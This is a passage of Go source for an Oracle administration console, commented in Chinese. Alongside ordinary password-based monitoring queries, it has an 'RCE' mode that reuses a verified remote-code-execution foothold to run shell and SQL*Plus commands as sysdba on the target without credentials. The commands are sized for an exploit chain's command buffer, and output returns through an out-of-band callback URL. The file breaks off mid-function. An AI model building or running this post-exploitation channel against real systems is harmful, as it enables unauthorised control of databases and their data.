package main

import (
	"context"
	"crypto/rand"
	"database/sql"
	"encoding/csv"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"sync"
	"time"

	goora "github.com/sijms/go-ora/v2"
)

// ---- 运维管理：已连接 Oracle 实例的会话与查询能力（连接仅保存在内存，不保存密码） ----

type OpsSession struct {
	ID            string `json:"id"`
	Name          string `json:"name"`
	Host          string `json:"host"`
	Port          int    `json:"port"`
	Service       string `json:"service"`
	User          string `json:"user"`
	Role          string `json:"role"`
	UseSSL        bool   `json:"use_ssl"`
	ConnectedAt   string `json:"connected_at"`
	Version       string `json:"version,omitempty"`
	InstanceName  string `json:"instance_name,omitempty"`
	InstanceState string `json:"instance_state,omitempty"`
	Mode          string `json:"mode,omitempty"`
	Target        string `json:"target,omitempty"`
	CallbackURL   string `json:"callback_url,omitempty"`

	db *sql.DB
}

var opsStore = struct {
	sync.Mutex
	sessions map[string]*OpsSession
}{sessions: make(map[string]*OpsSession)}

var opsRunTargetCommand = runTargetCommand

type opsConnectRequest struct {
	Name        string `json:"name"`
	Host        string `json:"host"`
	Port        int    `json:"port"`
	Service     string `json:"service"`
	User        string `json:"user"`
	Password    string `json:"password"`
	Role        string `json:"role"`
	UseSSL      bool   `json:"use_ssl"`
	SSLVerify   *bool  `json:"ssl_verify"`
	Mode        string `json:"mode"`
	Target      string `json:"target"`
	CallbackURL string `json:"callback_url"`
}

func opsApplyTLSOptions(opts map[string]string, useSSL bool, verify *bool) {
	if !useSSL {
		return
	}
	opts["SSL"] = "true"
	opts["SSL VERIFY"] = "true"
	if verify != nil && !*verify {
		opts["SSL VERIFY"] = "false"
	}
}

func opsIsRCE(sess *OpsSession) bool {
	return sess != nil && strings.EqualFold(strings.TrimSpace(sess.Mode), "rce")
}

func opsNewID() string {
	b := make([]byte, 10)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func opsGetSession(id string) (*OpsSession, bool) {
	opsStore.Lock()
	defer opsStore.Unlock()
	s, ok := opsStore.sessions[id]
	return s, ok
}

func opsSessionList() []OpsSession {
	opsStore.Lock()
	defer opsStore.Unlock()
	out := make([]OpsSession, 0, len(opsStore.sessions))
	for _, s := range opsStore.sessions {
		out = append(out, *s)
	}
	return out
}

func normalizeDBValue(v interface{}) interface{} {
	switch x := v.(type) {
	case nil:
		return nil
	case []byte:
		return string(x)
	case time.Time:
		return x.Format("2006-01-02 15:04:05")
	case int64, int32, int, float64, float32, bool, string:
		return x
	default:
		return fmt.Sprintf("%v", x)
	}
}

func normalizeOpsErr(err error) string {
	if err == nil {
		return ""
	}
	return strings.Join(strings.Fields(err.Error()), " ")
}

func opsQueryRows(ctx context.Context, db *sql.DB, query string) (rows []map[string]interface{}, err error) {
	defer func() {
		if r := recover(); r != nil {
			err = fmt.Errorf("查询结果解析异常: %v", r)
		}
	}()
	if db == nil {
		return nil, fmt.Errorf("数据库连接不可用，请重新连接")
	}
	rs, err := db.QueryContext(ctx, query)
	if err != nil {
		return nil, err
	}
	defer rs.Close()
	cols, err := rs.Columns()
	if err != nil {
		return nil, err
	}
	out := []map[string]interface{}{}
	for rs.Next() {
		vals := make([]interface{}, len(cols))
		ptrs := make([]interface{}, len(cols))
		for i := range vals {
			ptrs[i] = &vals[i]
		}
		if e := rs.Scan(ptrs...); e != nil {
			return nil, e
		}
		m := make(map[string]interface{}, len(cols))
		for i, c := range cols {
			m[strings.ToLower(c)] = normalizeDBValue(vals[i])
		}
		out = append(out, m)
	}
	if e := rs.Err(); e != nil {
		return nil, e
	}
	return out, nil
}

func opsQueryRowsTimeout(db *sql.DB, timeout time.Duration, query string) ([]map[string]interface{}, error) {
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	return opsQueryRows(ctx, db, query)
}

const (
	opsInstanceSQL = `SELECT instance_name, instance_number, host_name, version, status,
		TO_CHAR(startup_time,'YYYY-MM-DD HH24:MI:SS') AS startup_time,
		ROUND((SYSDATE - startup_time)*24*60) AS uptime_minutes
		FROM v$instance`
	opsDatabaseSQL     = `SELECT name, db_unique_name, open_mode, log_mode, database_role, force_logging, flashback_on FROM v$database`
	opsVersionSQL      = `SELECT banner FROM v$version WHERE ROWNUM = 1`
	opsSessionStatsSQL = `SELECT COUNT(*) AS total_sessions,
		NVL(SUM(CASE WHEN status='ACTIVE' THEN 1 ELSE 0 END),0) AS active_sessions,
		NVL(SUM(CASE WHEN username IS NOT NULL THEN 1 ELSE 0 END),0) AS user_sessions
		FROM v$session`
	opsSgaSQL        = `SELECT ROUND(NVL(SUM(value),0)/1024/1024,1) AS sga_mb FROM v$sga`
	opsPgaSQL        = `SELECT ROUND(NVL(MAX(CASE WHEN name='total PGA allocated' THEN value END),0)/1024/1024,1) AS pga_mb FROM v$pgastat`
	opsTablespaceSQL = `SELECT t.tablespace_name AS name, t.contents AS type, t.status AS status,
		ROUND(NVL(df.total_bytes,0)/1024/1024,1) AS total_mb,
		CASE WHEN t.contents='TEMPORARY' THEN 0 ELSE ROUND(GREATEST(NVL(df.total_bytes,0) - NVL(fs.free_bytes,0), 0)/1024/1024,1) END AS used_mb,
		CASE WHEN t.contents='TEMPORARY' THEN ROUND(NVL(df.total_bytes,0)/1024/1024,1) ELSE ROUND(NVL(fs.free_bytes,0)/1024/1024,1) END AS free_mb,
		CASE WHEN t.contents='TEMPORARY' THEN 0 WHEN NVL(df.total_bytes,0) > 0 THEN ROUND(GREATEST(NVL(df.total_bytes,0) - NVL(fs.free_bytes,0),0)/df.total_bytes*100,1) ELSE 0 END AS used_pct,
		NVL(df.files,0) AS files, NVL(df.autoext,'NO') AS autoext
		FROM dba_tablespaces t
		LEFT JOIN (SELECT tablespace_name, SUM(bytes) total_bytes, COUNT(*) files,
			CASE WHEN MAX(CASE WHEN autoextensible='YES' THEN 1 ELSE 0 END)=1 THEN 'YES' ELSE 'NO' END autoext
			FROM (SELECT tablespace_name, bytes, autoextensible FROM dba_data_files
				UNION ALL
				SELECT tablespace_name, bytes, autoextensible FROM dba_temp_files)
			GROUP BY tablespace_name) df ON df.tablespace_name = t.tablespace_name
		LEFT JOIN (SELECT tablespace_name, SUM(bytes) free_bytes FROM dba_free_space GROUP BY tablespace_name) fs ON fs.tablespace_name = t.tablespace_name
		ORDER BY used_pct DESC, t.tablespace_name`
	opsSessionsSQL = `SELECT s.sid AS sid, s.serial# AS serial, s.username AS username, s.status AS status,
		s.machine AS machine, s.program AS program, s.module AS module, s.sql_id AS sql_id,
		s.event AS event, s.wait_class AS wait_class, s.last_call_et AS elapsed_sec,
		TO_CHAR(s.logon_time,'YYYY-MM-DD HH24:MI:SS') AS logon_time, s.service_name AS service_name
		FROM v$session s WHERE s.type = 'USER'
		ORDER BY CASE WHEN s.status = 'ACTIVE' THEN 0 ELSE 1 END, s.last_call_et DESC`
	opsTopSQLSQL = `SELECT * FROM (
		SELECT sql_id AS sql_id, ROUND(elapsed_time/1000000,2) AS elapsed_sec, executions AS executions,
		ROUND(elapsed_time/GREATEST(executions,1)/1000,1) AS avg_ms,
		ROUND(buffer_gets) AS buffer_gets, disk_reads AS disk_reads, rows_processed AS rows_processed,
		parsing_schema_name AS schema_name, SUBSTR(REPLACE(sql_text, CHR(10), ' '),1,160) AS sql_text
		FROM v$sqlarea ORDER BY elapsed_time DESC
	) WHERE ROWNUM <= 15`
	opsWaitSQL = `SELECT * FROM (
		SELECT event AS event, wait_class AS wait_class, total_waits AS total_waits,
		ROUND(time_waited/100,2) AS time_waited_sec, ROUND(average_wait,2) AS avg_wait_cs
		FROM v$system_event WHERE wait_class <> 'Idle' ORDER BY time_waited DESC
	) WHERE ROWNUM <= 15`
	opsParametersSQL = `SELECT name AS name, value AS value, isdefault AS isdefault, ismodified AS ismodified,
		SUBSTR(description,1,160) AS description FROM v$parameter ORDER BY name`
	opsPDBSQL = `SELECT name AS name, open_mode AS open_mode, restricted AS restricted,
		TO_CHAR(open_time,'YYYY-MM-DD HH24:MI:SS') AS open_time FROM v$pdbs ORDER BY name`
	opsAlertLogSQL = `SELECT * FROM (
		SELECT TO_CHAR(originating_timestamp,'YYYY-MM-DD HH24:MI:SS') AS ts,
		SUBSTR(message_text,1,400) AS message
		FROM v$diag_alert_ext ORDER BY originating_timestamp DESC
	) WHERE ROWNUM <= 100`
)

func opsOverviewData(s *OpsSession) map[string]interface{} {
	data := map[string]interface{}{}
	errs := map[string]string{}
	run := func(key, query string, timeout time.Duration) []map[string]interface{} {
		rs, err := opsQueryRowsTimeout(s.db, timeout, query)
		if err != nil {
			errs[key] = normalizeOpsErr(err)
			return nil
		}
		return rs
	}
	if rs := run("instance", opsInstanceSQL, 10*time.Second); rs != nil {
		data["instance"] = rs
	}
	if rs := run("database", opsDatabaseSQL, 10*time.Second); rs != nil {
		data["database"] = rs
	}
	if rs := run("version", opsVersionSQL, 10*time.Second); rs != nil {
		data["version"] = rs
	}
	if rs := run("session_stats", opsSessionStatsSQL, 10*time.Second); rs != nil {
		data["session_stats"] = rs
	}
	mem := map[string]interface{}{}
	if rs := run("sga", opsSgaSQL, 10*time.Second); len(rs) > 0 {
		mem["sga_mb"] = rs[0]["sga_mb"]
	}
	if rs := run("pga", opsPgaSQL, 10*time.Second); len(rs) > 0 {
		mem["pga_mb"] = rs[0]["pga_mb"]
	}
	data["memory"] = mem
	if rs := run("tablespaces", opsTablespaceSQL, 15*time.Second); rs != nil {
		if len(rs) > 8 {
			rs = rs[:8]
		}
		data["tablespaces"] = rs
	}
	if rs := run("wait_events", opsWaitSQL, 12*time.Second); rs != nil {
		if len(rs) > 8 {
			rs = rs[:8]
		}
		data["wait_events"] = rs
	}
	if rs := run("pdbs", opsPDBSQL, 10*time.Second); rs != nil {
		data["pdbs"] = rs
	}
	if len(errs) > 0 {
		data["errors"] = errs
	}
	return data
}

func parseOpsHost(raw string, port int) (host string, outPort int, err error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return "", 0, fmt.Errorf("请填写数据库主机地址")
	}
	if strings.Contains(raw, "://") {
		u, e := url.Parse(raw)
		if e != nil || u.Hostname() == "" {
			return "", 0, fmt.Errorf("主机 URL 解析失败")
		}
		host = u.Hostname()
		if p, e2 := strconv.Atoi(u.Port()); e2 == nil && p > 0 {
			port = p
		}
	} else if h, p, e := net.SplitHostPort(raw); e == nil {
		host = h
		if pn, e2 := strconv.Atoi(p); e2 == nil {
			port = pn
		}
	} else {
		host = strings.Trim(raw, "[]")
	}
	host = strings.TrimSpace(host)
	if host == "" {
		return "", 0, fmt.Errorf("数据库主机为空")
	}
	if strings.ContainsAny(host, " \r\n") {
		return "", 0, fmt.Errorf("数据库主机包含非法字符")
	}
	if port <= 0 {
		port = 1521
	}
	if port > 65535 {
		return "", 0, fmt.Errorf("数据库端口无效: %d", port)
	}
	return host, port, nil
}

type opsRCEQueryResult struct {
	Columns   []string
	Rows      []map[string]interface{}
	Truncated bool
}

func opsNormalizeMaxRows(maxRows int) int {
	if maxRows <= 0 {
		return 200
	}
	if maxRows > 500 {
		return 500
	}
	return maxRows
}

func opsCheckExitCode(code string) error {
	code = strings.TrimSpace(code)
	if code == "" {
		return fmt.Errorf("通道回显缺少退出码，不能认定操作成功")
	}
	n, err := strconv.Atoi(code)
	if err != nil || n != 0 {
		return fmt.Errorf("通道回显退出码异常: %s", code)
	}
	return nil
}

func opsParseRCEQueryOutput(raw string, maxRows int) (opsRCEQueryResult, error) {
	result := opsRCEQueryResult{Columns: []string{}, Rows: []map[string]interface{}{}}
	var kept []string
	inQuotes, noRows := false, false
	for _, ln := range strings.Split(raw, "\n") {
		t := strings.TrimSpace(ln)
		upper := strings.ToUpper(t)
		if !inQuotes {
			if strings.HasPrefix(t, "__X=") {
				code := strings.TrimSpace(strings.TrimPrefix(t, "__X="))
				if code == "" {
					return result, fmt.Errorf("通道回显退出码为空")
				}
				if err := opsCheckExitCode(code); err != nil {
					return result, err
				}
				continue
			}
			if strings.HasPrefix(upper, "ORA-") || strings.HasPrefix(upper, "SP2-") || strings.HasPrefix(upper, "ERROR") {
				return result, fmt.Errorf("SQL 执行失败: %s", t)
			}
			if strings.EqualFold(t, "no rows selected.") || strings.EqualFold(t, "no rows selected") {
				noRows = true
				continue
			}
			if t == "" || strings.HasPrefix(t, "已用时间") || strings.HasPrefix(t, "Elapsed:") {
				continue
			}
			fields := strings.Fields(strings.ToLower(t))
			if len(fields) == 3 && fields[1] == "rows" && fields[2] == "selected." {
				if _, err := strconv.Atoi(fields[0]); err == nil {
					continue
				}
			}
			if strings.EqualFold(t, "1 row selected.") {
				continue
			}
		}
		kept = append(kept, ln)
		// SQL diagnostics/footer lines inside a quoted multiline cell are data.
		for i := 0; i < len(ln); i++ {
			if ln[i] == '"' {
				if inQuotes && i+1 < len(ln) && ln[i+1] == '"' {
					i++
					continue
				}
				inQuotes = !inQuotes
			}
		}
	}
	if len(kept) == 0 {
		if noRows {
			return result, nil
		}
		return result, fmt.Errorf("SQL 回显缺少 CSV 结果或明确的 no rows 提示")
	}
	reader := csv.NewReader(strings.NewReader(strings.Join(kept, "\n")))
	reader.TrimLeadingSpace = true
	headers, err := reader.Read()
	if err != nil {
		return result, fmt.Errorf("CSV 列名解析失败: %w", err)
	}
	if !strings.HasPrefix(strings.TrimSpace(kept[0]), "\"") {
		return result, fmt.Errorf("SQL 回显不是有效的 CSV 结果")
	}
	seen := make(map[string]bool, len(headers))
	for i, h := range headers {
		headers[i] = strings.ToLower(strings.TrimSpace(h))
		if headers[i] == "" || seen[headers[i]] {
			return result, fmt.Errorf("CSV 列名为空或重复，无法无损映射结果")
		}
		seen[headers[i]] = true
	}
	result.Columns = headers
	maxRows = opsNormalizeMaxRows(maxRows)
	for {
		rec, err := reader.Read()
		if err == io.EOF {
			break
		}
		if err != nil {
			return opsRCEQueryResult{}, fmt.Errorf("CSV 行解析失败: %w", err)
		}
		if len(result.Rows) >= maxRows {
			result.Truncated = true
			continue // Validate remaining rows rather than hiding a late SQL/CSV failure.
		}
		row := make(map[string]interface{}, len(headers))
		for i, h := range headers {
			row[h] = rec[i]
		}
		result.Rows = append(result.Rows, row)
	}
	return result, nil
}

func opsRCELines(rows []map[string]interface{}) []string {
	out := make([]string, 0, len(rows))
	for _, row := range rows {
		if v, ok := row["r"]; ok {
			out = append(out, fmt.Sprintf("%v", v))
			continue
		}
		if len(row) == 1 {
			for _, v := range row {
				out = append(out, fmt.Sprintf("%v", v))
			}
		}
	}
	return out
}

func opsRCEQuery(ctx context.Context, sess *OpsSession, sqlText string) ([]map[string]interface{}, error) {
	result, err := opsRCEQueryLimited(ctx, sess, sqlText, 500)
	if err != nil {
		return nil, err
	}
	if result.Truncated {
		return nil, fmt.Errorf("RCE 运维查询结果超过 500 行，已截断；请改用带行数限制的 SQL 查询")
	}
	return result.Rows, nil
}

func opsRCEQueryLimited(ctx context.Context, sess *OpsSession, sqlText string, maxRows int) (opsRCEQueryResult, error) {
	if !opsIsRCE(sess) {
		return opsRCEQueryResult{}, fmt.Errorf("RCE 会话不可用")
	}
	plan, err := opsPrepareSQL(sqlText, "rce", false, maxRows)
	if err != nil {
		return opsRCEQueryResult{}, err
	}
	if err := ctx.Err(); err != nil {
		return opsRCEQueryResult{}, err
	}
	escaped := strings.ReplaceAll(plan.Query, "'", "'\\''")
	cmd := fmt.Sprintf(". /tmp/v;printf '%%s\\n' 'SET MARKUP CSV ON' 'SET LINES 32767' '%s;' 'EXIT'|$S -S / as sysdba", escaped)
	host, port, _, err := parseVerifyTarget(sess.Target, sess.Service)
	if err != nil {
		return opsRCEQueryResult{}, err
	}
	useLocal := sess.CallbackURL == "" && (host == "127.0.0.1" || host == "localhost" || host == "::1") && detectLab().Online
	raw, err := opsRunTargetCommand(ctx, host, port, sess.Service, cmd, 64, 100*time.Millisecond, 5*time.Second, useLocal, sess.CallbackURL)
	if err != nil {
		return opsRCEQueryResult{}, err
	}
	return opsParseRCEQueryOutput(raw, plan.MaxRows)
}

func handleOpsConnect(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req opsConnectRequest
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	if strings.EqualFold(strings.TrimSpace(req.Mode), "rce") {
		state.Lock()
		verified := state.Verify
		state.Unlock()
		if verified == nil || !verified.ConsoleReady {
			jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "RCE 通道运维需要先完成 RCE 探测验证并成功回显"})
			return
		}
		tgt := req.Target
		if strings.TrimSpace(tgt) == "" {
			tgt = verified.Target
		}
		host, port, err := parseOpsHost(tgt, req.Port)
		if err != nil {
			jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": err.Error()})
			return
		}
		vh, vp, _, verr := parseVerifyTarget(verified.Target, verified.Service)
		if verr == nil && (host != vh || port != vp) {
			jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "RCE 通道只能管理已验证的目标，请重新执行 RCE 探测验证"})
			return
		}
		sess := &OpsSession{
			ID: opsNewID(), Name: fmt.Sprintf("RCE@%s:%d/%s", host, port, verified.Service),
			Host: host, Port: port, Service: verified.Service, User: "OS sysdba (via RCE)",
			Role: "RCE", ConnectedAt: time.Now().Format("2006-01-02 15:04:05"),
			Version: verified.DBVersion, Mode: "rce", Target: verified.Target,
			CallbackURL: req.CallbackURL,
		}
		if sess.CallbackURL == "" {
			sess.CallbackURL = verified.CallbackURL
		}
		useLocal := sess.CallbackURL == "" && (host == "127.0.0.1" || host == "localhost" || host == "::1") && detectLab().Online
		raw, err := opsRunTargetCommand(r.Context(), host, port, sess.Service, o24HostInfoCmd, 64, 100*time.Millisecond, 5*time.Second, useLocal, sess.CallbackURL)
		if err != nil {
			jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "运维环境初始化失败: " + normalizeOpsErr(err)})
			return
		}
		_, code := parseWrappedOutput(raw)
		if err := opsCheckExitCode(code); err != nil {
			jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "运维环境初始化失败: " + normalizeOpsErr(err)})
			return
		}
		state.Lock()
		current := state.Verify == verified
		state.Unlock()
		if !current {
			jsonResponse(w, 409, map[string]interface{}{"ok": false, "error": "验证目标已变化，请重新连接"})
			return
		}
		opsStore.Lock()
		opsStore.sessions[sess.ID] = sess
		opsStore.Unlock()
		jsonResponse(w, 200, map[string]interface{}{
			"ok": true, "session": sess, "sessions": opsSessionList(),
			"message": "已通过 RCE 通道连接（无需数据库密码）",
		})
		return
	}
	host, port, err := parseOpsHost(req.Host, req.Port)
	if err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": err.Error()})
		return
	}
	service := strings.TrimSpace(req.Service)
	if service == "" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请填写 Oracle 服务名（如 FREEPDB1 / FREEXDB）"})
		return
	}
	user := strings.TrimSpace(req.User)
	if user == "" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请填写数据库用户名"})
		return
	}
	if req.Password == "" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请填写数据库密码"})
		return
	}
	role := strings.ToUpper(strings.TrimSpace(req.Role))
	if role == "NORMAL" {
		role = ""
	}
	if role != "" && role != "SYSDBA" && role != "SYSOPER" {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "无效的权限角色（仅支持 NORMAL / SYSDBA / SYSOPER）"})
		return
	}
	opts := map[string]string{
		"CONNECT TIMEOUT": "8",
		"TIMEOUT":         "20",
		"PROGRAM":         "Oracle24Shell Console",
	}
	if role != "" {
		opts["DBA PRIVILEGE"] = role
	}
	opsApplyTLSOptions(opts, req.UseSSL, req.SSLVerify)
	dsn := goora.BuildUrl(host, port, service, user, req.Password, opts)
	db, err := sql.Open("oracle", dsn)
	if err != nil {
		msg := strings.ReplaceAll(err.Error(), req.Password, "***")
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "创建连接失败: " + msg})
		return
	}
	db.SetMaxOpenConns(4)
	db.SetMaxIdleConns(2)
	db.SetConnMaxLifetime(20 * time.Minute)
	ctx, cancel := context.WithTimeout(context.Background(), 12*time.Second)
	pingErr := db.PingContext(ctx)
	cancel()
	if pingErr != nil {
		_ = db.Close()
		msg := strings.ReplaceAll(normalizeOpsErr(pingErr), req.Password, "***")
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "连接 Oracle 失败: " + msg})
		return
	}
	name := strings.TrimSpace(req.Name)
	if name == "" {
		name = fmt.Sprintf("%s@%s:%d/%s", user, host, port, service)
	}
	sess := &OpsSession{
		ID: opsNewID(), Name: name, Host: host, Port: port, Service: service,
		User: user, Role: role, UseSSL: req.UseSSL,
		ConnectedAt: time.Now().Format("2006-01-02 15:04:05"), db: db,
	}
	if rs, e := opsQueryRowsTimeout(db, 8*time.Second, opsInstanceSQL); e == nil && len(rs) > 0 {
		if v, ok := rs[0]["version"]; ok && v != nil {
			sess.Version = fmt.Sprint(v)
		}
		if v, ok := rs[0]["instance_name"]; ok && v != nil {
			sess.InstanceName = fmt.Sprint(v)
		}
		if v, ok := rs[0]["status"]; ok && v != nil {
			sess.InstanceState = fmt.Sprint(v)
		}
	}
	if rs, e := opsQueryRowsTimeout(db, 8*time.Second, opsVersionSQL); e == nil && len(rs) > 0 {
		banner := fmt.Sprint(rs[0]["banner"])
		extracted := ""
		if i := strings.Index(banner, "Release "); i >= 0 {
			rest := banner[i+len("Release "):]
			if fields := strings.Fields(rest); len(fields) > 0 && strings.Count(fields[0], ".") >= 2 {
				extracted = strings.TrimRight(fields[0], ".,;")
			}
		}
		if extracted != "" {
			sess.Version = extracted
		} else if sess.Version == "" {
			sess.Version = banner
		}
	}
	opsStore.Lock()
	opsStore.sessions[sess.ID] = sess
	opsStore.Unlock()
	jsonResponse(w, 200, map[string]interface{}{
		"ok": true, "session": sess, "sessions": opsSessionList(),
		"message": "已连接 " + name,
	})
}

func handleOpsDisconnect(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		SessionID string `json:"session_id"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	opsStore.Lock()
	sess, ok := opsStore.sessions[req.SessionID]
	if ok {
		delete(opsStore.sessions, req.SessionID)
	}
	opsStore.Unlock()
	if !ok {
		jsonResponse(w, 404, map[string]interface{}{"ok": false, "error": "会话不存在或已断开"})
		return
	}
	if !opsIsRCE(sess) && sess.db != nil {
		if err := sess.db.Close(); err != nil {
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "sessions": opsSessionList(), "error": "会话已移除，但关闭数据库连接失败: " + normalizeOpsErr(err)})
			return
		}
	}
	jsonResponse(w, 200, map[string]interface{}{"ok": true, "sessions": opsSessionList(), "message": "已断开连接"})
}

func handleOpsSessions(w http.ResponseWriter, r *http.Request) {
	if !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	jsonResponse(w, 200, map[string]interface{}{"ok": true, "sessions": opsSessionList()})
}

func handleOpsAction(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || !authOK(r) {
		jsonResponse(w, 403, map[string]interface{}{"ok": false, "error": "token invalid"})
		return
	}
	var req struct {
		SessionID string `json:"session_id"`
		Action    string `json:"action"`
	}
	if err := decodeBody(r, &req); err != nil {
		jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "请求解析失败"})
		return
	}
	sess, ok := opsGetSession(req.SessionID)
	if !ok {
		jsonResponse(w, 404, map[string]interface{}{"ok": false, "error": "连接会话不存在或已断开，请重新连接"})
		return
	}
	action := strings.ToLower(strings.TrimSpace(req.Action))
	if opsIsRCE(sess) {
		// 受利用链命令缓冲区（约 460 字节，远程还需容纳 OOB 回传包装）限制，
		// 内置运维查询均压缩为单列拼接，返回后再还原为前端需要的字段。
		short := map[string]string{
			"overview":    `SELECT instance_name||'|'||status||'|'||version||'|'||host_name||'|'||(SYSDATE-startup_time)||'|'||(SELECT open_mode FROM v$database) AS r FROM v$instance`,
			"tablespaces": `SELECT tablespace_name||'|'||ROUND(SUM(bytes)/1048576,1)||'|'||COUNT(*) AS r FROM dba_data_files GROUP BY tablespace_name`,
			"sessions":    `SELECT sid||'|'||serial#||'|'||username||'|'||status||'|'||program AS r FROM v$session WHERE type='USER'`,
			"performance": `SELECT sql_id||'|'||ROUND(elapsed_time/1000000,2) AS r FROM (SELECT * FROM v$sqlarea ORDER BY elapsed_time DESC) WHERE ROWNUM<=15`,
			"parameters":  `SELECT name||'|'||SUBSTR(value,1,160)||'|'||isdefault AS r FROM v$parameter WHERE ROWNUM<=200`,
			"alertlog":    `SELECT TO_CHAR(originating_timestamp,'MM-DD HH24:MI')||'|'||SUBSTR(message_text,1,120) AS r FROM v$diag_alert_ext ORDER BY originating_timestamp DESC FETCH FIRST 50 ROWS ONLY`,
			"pdbs":        `SELECT name||'|'||open_mode AS r FROM v$pdbs`,
		}
		sqlText, exists := short[action]
		if !exists {
			jsonResponse(w, 400, map[string]interface{}{"ok": false, "error": "未知运维操作: " + action})
			return
		}
		rows, e := opsRCEQuery(r.Context(), sess, sqlText)
		if e != nil {
			jsonResponse(w, 200, map[string]interface{}{"ok": false, "error": "RCE 通道查询失败: " + normalizeOpsErr(e)})
			return
		}
		lines := opsRCELines(rows)
		switch action {
		case "overview":
			inst := map[string]interface{}{}
			db := map[string]interface{}{}
			if len(lines) > 0 {
				p := strings.Split(lines[0], "|")
				get := func(i int) string {
					if i < len(p) {
						return strings.TrimSpace(p[i])
					}
					return "-"
				}
				inst = map[string]interface{}{
					"instance_name": get(0), "status": get(1), "version": get(2),
					"host_name": get(3), "uptime_minutes": func() string {
						if f, err := strconv.ParseFloat(get(4), 64); err == nil {
							return strconv.FormatFloat(f*1440, 'f', 0, 64)
						}
						return get(4)
					}(), "startup_time": "-",
				}
				db = map[string]interface{}{
					"name": get(0), "db_unique_name": "-", "open_mode": get(5),
					"log_mode": "-", "database_role": "-", "force_logging": "-", "flashback_on": "-",
				}
			}
			instances := []map[string]interface{}{}
			databases := []map[string]interface{}{}
			versions := []map[string]interface{}{}
			if len(inst) > 0 {
				instances = append(instances, inst)
				databases = append(databases, db)
				if version := fmt.Sprint(inst["version"]); version != "" && version != "-" {
					versions = append(versions, map[string]interface{}{"banner": "Oracle Database " + version})
				}
			}
			data := map[string]interface{}{
				"instance":      instances,
				"database":      databases,
				"version":       versions,
				"session_stats": []map[string]interface{}{},
				"memory":        map[string]interface{}{}, "tablespaces": []map[string]interface{}{},
				"wait_events": []map[string]interface{}{}, "pdbs": []map[string]interface{}{},
				"rce_mode": true,
			}
			jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "data": data})
			return
		case "tablespaces":
			out := make([]map[string]interface{}, 0, len(lines))
			for _, ln := range lines {
				p := strings.Split(ln, "|")
				row := map[string]interface{}{"type": "-", "status": "-", "used_mb": "-", "free_mb": "-", "autoext": "-"}
				if len(p) > 0 {
					row["name"] = strings.TrimSpace(p[0])
				}
				if len(p) > 1 {
					row["total_mb"] = strings.TrimSpace(p[1])
				}
				if len(p) > 2 {
					row["files"] = strings.TrimSpace(p[2])
				}
				out = append(out, row)
			}
			jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": out, "rce_mode": true})
			return
		case "sessions":
			out := make([]map[string]interface{}, 0, len(lines))
			for _, ln := range lines {
				p := strings.SplitN(ln, "|", 5)
				get := func(i int) interface{} {
					if i < len(p) {
						return strings.TrimSpace(p[i])
					}
					return "-"
				}
				out = append(out, map[string]interface{}{
					"sid": get(0), "serial": get(1), "username": get(2),
					"status": get(3), "program": get(4), "machine": "-",
					"sql_id": "-", "event": "-", "elapsed_sec": "-", "logon_time": "-",
				})
			}
			jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": out, "rce_mode": true})
			return
		case "performance":
			out := make([]map[string]interface{}, 0, len(lines))
			for _, ln := range lines {
				p := strings.SplitN(ln, "|", 2)
				row := map[string]interface{}{"executions": "-", "avg_ms": "-", "buffer_gets": "-", "disk_reads": "-", "rows_processed": "-", "schema_name": "-", "sql_text": "-"}
				if len(p) > 0 {
					row["sql_id"] = strings.TrimSpace(p[0])
				}
				if len(p) > 1 {
					row["elapsed_sec"] = strings.TrimSpace(p[1])
				}
				out = append(out, row)
			}
			jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "top_sql": out, "wait_events": []map[string]interface{}{}, "note": "RCE 通道精简模式", "rce_mode": true})
			return
		case "parameters":
			out := make([]map[string]interface{}, 0, len(lines))
			for _, ln := range lines {
				p := strings.SplitN(ln, "|", 3)
				row := map[string]interface{}{"value": "-", "isdefault": "-", "ismodified": "-", "description": "-"}
				if len(p) > 0 {
					row["name"] = strings.TrimSpace(p[0])
				}
				if len(p) > 1 {
					row["value"] = strings.TrimSpace(p[1])
				}
				if len(p) > 2 {
					row["isdefault"] = strings.TrimSpace(p[2])
				}
				out = append(out, row)
			}
			jsonResponse(w, 200, map[string]interface{}{"ok": true, "action": action, "rows": out, "rce_mode": true})
			return
		case "alertlog":
			out := make([]map[string]interface{}, 0, len(lines))
			for _, ln := range lines {
				p := strings.SplitN(ln, "|", 2)
				row := map[string]interface{}{"ts": "-", "message": "-"}
				if len(p) > 0 {
					row["ts"] = strings.TrimSpace(p[0])
					row["message"] = strings.TrimSpace(p[0])
				}
				if len(p) > 1 {
